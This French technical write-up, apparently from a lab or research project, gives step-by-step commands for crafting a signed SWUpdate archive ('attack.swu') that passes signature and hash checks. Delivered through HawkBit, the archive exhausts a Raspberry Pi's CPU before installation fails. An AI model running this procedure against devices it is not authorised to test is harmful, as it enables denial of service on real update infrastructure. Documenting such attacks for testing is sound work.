# Confection de l'Archive de Mise à Jour (.swu)

Ce document explique le processus technique utilisé pour générer dynamiquement les archives de mise à jour (`.swu`) lors de l'attaque. L'objectif est de créer un fichier qui passe la vérification initiale de l'en-tête, forçant ainsi le Raspberry Pi à allouer 100% de ses ressources CPU au calcul du hachage de la charge utile.

L'archive SWUpdate nécessite trois éléments fondamentaux, empaquetés dans un ordre précis :

1. Le fichier de métadonnées (`sw-description`).
2. La signature cryptographique (`sw-description.sig`).
3. La charge utile (ici, une copie du noyau `kernel8.img`).

## Étape 1 : Récupération de la charge utile (Payload)

Au lieu de générer des données aléatoires, nous utilisons une copie exacte du noyau Linux actuel du Raspberry Pi (`kernel8.img`). Cela offre deux avantages : la taille du fichier est conséquente (garantissant un temps de calcul HASH long) et le fichier est parfaitement réaliste, ce qui rend l'attaque indiscernable d'une véritable mise à jour lors du téléchargement.

```bash
# Copie du noyau existant pour servir de fausse mise à jour
cp /chemin/vers/sauvegarde/kernel8.img ./kernel8.img
```

## Étape 2 : Calcul de l'empreinte cryptographique

Pour que SWUpdate accepte de lire le fichier en entier et fasse chauffer le CPU, le hachage déclaré dans les métadonnées doit correspondre parfaitement au fichier fourni. Nous calculons donc le vrai hash SHA-256 de ce noyau.

```bash
sha256sum kernel8.img
```

## Étape 3 : Création du fichier `sw-description`

Nous construisons le fichier de configuration de l'archive. Il indique à SWUpdate la compatibilité matérielle (Raspberry Pi rev 1.0) et intègre le hash calculé à l'étape précédente.

```text
software =
{
    version = "1.0";
    hardware-compatibility = [ "rpi", "1.0"];
    files: (
        {
            filename = "kernel8.img";
            path = "/tmp/update_test";
            sha256 = "<VRAI_HASH_CALCULE_A_L_ETAPE_2>";
        }
    );
};
```

## Étape 4 : Signature cryptographique de l'en-tête

C'est l'étape de sécurité critique. Nous utilisons la clé privée (`swupdate-priv.pem`) pour signer le fichier `sw-description`. Sur la cible, la clé publique correspondante (`swupdate-cert.pem`) permettra de valider cette signature. C'est cette validation réussie qui autorise SWUpdate à passer au hachage lourd de l'image du noyau.

```bash
openssl dgst -sha256 -sign swupdate-priv.pem sw-description > sw-description.sig
```

## Étape 5 : Empaquetage au format `.swu`

SWUpdate attend une archive au format `cpio` (avec le format d'en-tête `crc`). L'ordre des fichiers est vital : les métadonnées et la signature doivent obligatoirement se trouver au début de l'archive pour être lues en premier.

```bash
echo -e "sw-description\nsw-description.sig\nkernel8.img" | cpio -ov -H crc > attack.swu
```

## Conclusion de la fabrication

Le fichier `attack.swu` généré est ensuite envoyé à l'API de HawkBit. Du point de vue de la cible, la mise à jour est totalement légitime (la signature est bonne, le hash correspond), le CPU est donc sollicité au maximum pour vérifier l'intégralité du noyau. L'échec ne survient qu'au moment de l'installation finale, complétant ainsi le cycle d'épuisement des ressources.
